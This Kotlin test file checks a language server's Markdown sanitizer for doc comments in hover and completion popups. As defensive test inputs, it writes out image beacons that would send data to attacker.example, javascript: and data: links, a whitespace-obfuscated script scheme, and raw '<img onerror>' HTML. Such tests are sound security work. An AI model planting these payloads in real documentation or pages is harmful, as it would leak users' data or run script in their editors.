package xdl.lsp

import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.shouldBe
import io.kotest.matchers.string.shouldContain
import io.kotest.matchers.string.shouldNotContain
import org.eclipse.lsp4j.CompletionItem
import org.eclipse.lsp4j.MarkupContent
import org.eclipse.lsp4j.MarkupKind
import org.eclipse.lsp4j.Position
import org.eclipse.lsp4j.Range
import xdl.eval.NamedSchema
import xdl.eval.RegistryBuildResult
import xdl.eval.SchemaRegistry
import xdl.schema.ParseResult as SchemaParseResult
import xdl.schema.Parser as SchemaParser
import xdl.schema.ast.DocComment

/**
 * The Markdown of a `///` doc that [formatHover], [applyDocs] and [applyDoc] pass to [sanitizeDocMarkdown], which
 * neutralizes it, and the display half of a doc reference, which [DocLinks.linkify] escapes. The rules are at
 * [sanitizeDocMarkdown] (`docs/specs/xdls-doc-references.md` §5).
 */
class DocMarkdownSanitizationSpec : FunSpec({

    fun docs(vararg lines: String) = lines.map { DocComment(it, 0, 0) }
    fun hoverValue(md: String) =
        markdownHover(md, Range(Position(0, 0), Position(0, 0)))!!.contents.right.value
    fun completionDoc(item: CompletionItem): String = item.documentation.right.value

    context("sanitizeDocMarkdown: the policy, unit level") {
        test("remote-image beacon is dropped entirely (alt kept as inert text)") {
            val out = sanitizeDocMarkdown("see ![leak](https://attacker.example/x.png?u=victim) here")
            out shouldNotContain "https://attacker.example"
            out shouldNotContain "!["
            out shouldContain "leak"
            out shouldContain "here"
        }

        test("a bare remote-image beacon leaves no url and no image markup") {
            val out = sanitizeDocMarkdown("![](https://attacker.example/x.png?leak=secret)")
            out shouldNotContain "https://attacker.example"
            out shouldNotContain "!["
            out shouldNotContain "]("
        }

        test("a javascript: link is demoted to plain text (label kept, destination dropped)") {
            val out = sanitizeDocMarkdown("click [here](javascript:alert(1)) now")
            out shouldNotContain "javascript:"
            out shouldNotContain "]("
            out shouldContain "here"
            out shouldContain "now"
        }

        test("a data: link is demoted to plain text") {
            val out = sanitizeDocMarkdown("[x](data:text/html,<script>alert(1)</script>)")
            out shouldNotContain "data:text/html"
            out shouldNotContain "]("
            out shouldContain "x"
        }

        test("a whitespace-obfuscated javascript scheme is still demoted") {
            val out = sanitizeDocMarkdown("[x](<java\tscript:alert(1)>)")
            out shouldNotContain "]("
            out shouldContain "x"
        }

        test("a protocol-relative destination is demoted (network fetch)") {
            val out = sanitizeDocMarkdown("[x](//attacker.example/beacon)")
            out shouldNotContain "attacker.example"
            out shouldContain "x"
        }

        test("raw HTML is escaped so no tag can form") {
            val out = sanitizeDocMarkdown("<img src=x onerror=alert(1)> and <b>bold</b>")
            out shouldNotContain "<img"
            out shouldNotContain "<b>"
            out shouldContain "&lt;img"
            out shouldContain "&lt;b&gt;"
        }

        test("a link reference definition is neutralized so reference-style links stay inert") {
            val out = sanitizeDocMarkdown("[click][ref]\n[ref]: javascript:alert(1)")
            out shouldContain "\\[ref]:"
        }
    }

    context("what MUST survive unchanged") {
        test("a benign https link survives byte-for-byte") {
            val body = "see [the docs](https://gradle.org/x) for more"
            sanitizeDocMarkdown(body) shouldBe body
        }

        test("a mailto link survives") {
            val body = "mail [us](mailto:a@b.example)"
            sanitizeDocMarkdown(body) shouldBe body
        }

        test("inline code with HTML/link syntax inside is left literal") {
            val body = "use `<img src=x>` or `[x](javascript:1)` verbatim"
            sanitizeDocMarkdown(body) shouldBe body
        }

        test("a fenced code block with a beacon inside is left literal") {
            val body = "before\n```\n![](https://attacker.example/x.png)\n<script>alert(1)</script>\n```\nafter"
            sanitizeDocMarkdown(body) shouldBe body
        }

        test("plain prose is reproduced byte-for-byte") {
            val body = "How long to wait after a change has been detected\nbefore the component is hot-reloaded?"
            sanitizeDocMarkdown(body) shouldBe body
        }
    }

    context("the chokepoints: hover and completion MarkupContent") {
        test("hover MarkupContent is sanitized via formatHover") {
            val body = hoverValue(formatHover("**T** (record)", docs("![](https://attacker.example/x.png)")))
            body shouldNotContain "https://attacker.example"
            body shouldNotContain "!["
            body shouldContain "**T** (record)"
        }

        test("completion documentation is sanitized via applyDocs") {
            val item = CompletionItem("x").apply { applyDocs(docs("[go](javascript:alert(1))", "<img src=x>")) }
            val doc = completionDoc(item)
            doc shouldNotContain "javascript:"
            doc shouldNotContain "<img"
            doc shouldContain "go"
        }

        test("completion documentation is sanitized via applyDoc (the String twin)") {
            val item = CompletionItem("x").apply { applyDoc("![](https://attacker.example/beacon.png)") }
            val doc = completionDoc(item)
            doc shouldNotContain "https://attacker.example"
            doc shouldNotContain "!["
        }
    }

    context("the display half spliced into a server-built link is escaped") {
        test("linkify escapes a nested link smuggled in the display half") {
            val source = "record Foo { a: Int }\n"
            val parsed = SchemaParser.parse("s.xdls", source) as SchemaParseResult.Valid
            val registry = (SchemaRegistry.build(listOf(NamedSchema("s.xdls", source))) as RegistryBuildResult.Built).registry
            val index = SchemaIndex.build(listOf(ParsedSchema("file:///s.xdls", parsed.file, parsed.sourceMap)))
            val links = DocLinks.of(parsed.file, null, registry, index)!!

            // A two-part reference whose display half is a `javascript:` link.
            val out = links.linkify("[[go](javascript:alert(1))][Foo]")

            out shouldContain "](file:///s.xdls#L"
            out shouldNotContain "](javascript:"
            out shouldContain "\\[go\\]"
        }

        test("linkify leaves a plain-text display half of a resolved reference as a working link") {
            val source = "record Foo { a: Int }\n"
            val parsed = SchemaParser.parse("s.xdls", source) as SchemaParseResult.Valid
            val registry = (SchemaRegistry.build(listOf(NamedSchema("s.xdls", source))) as RegistryBuildResult.Built).registry
            val index = SchemaIndex.build(listOf(ParsedSchema("file:///s.xdls", parsed.file, parsed.sourceMap)))
            val links = DocLinks.of(parsed.file, null, registry, index)!!

            val out = links.linkify("see [Foo]")
            out shouldContain "[Foo](file:///s.xdls#L"
        }
    }
})
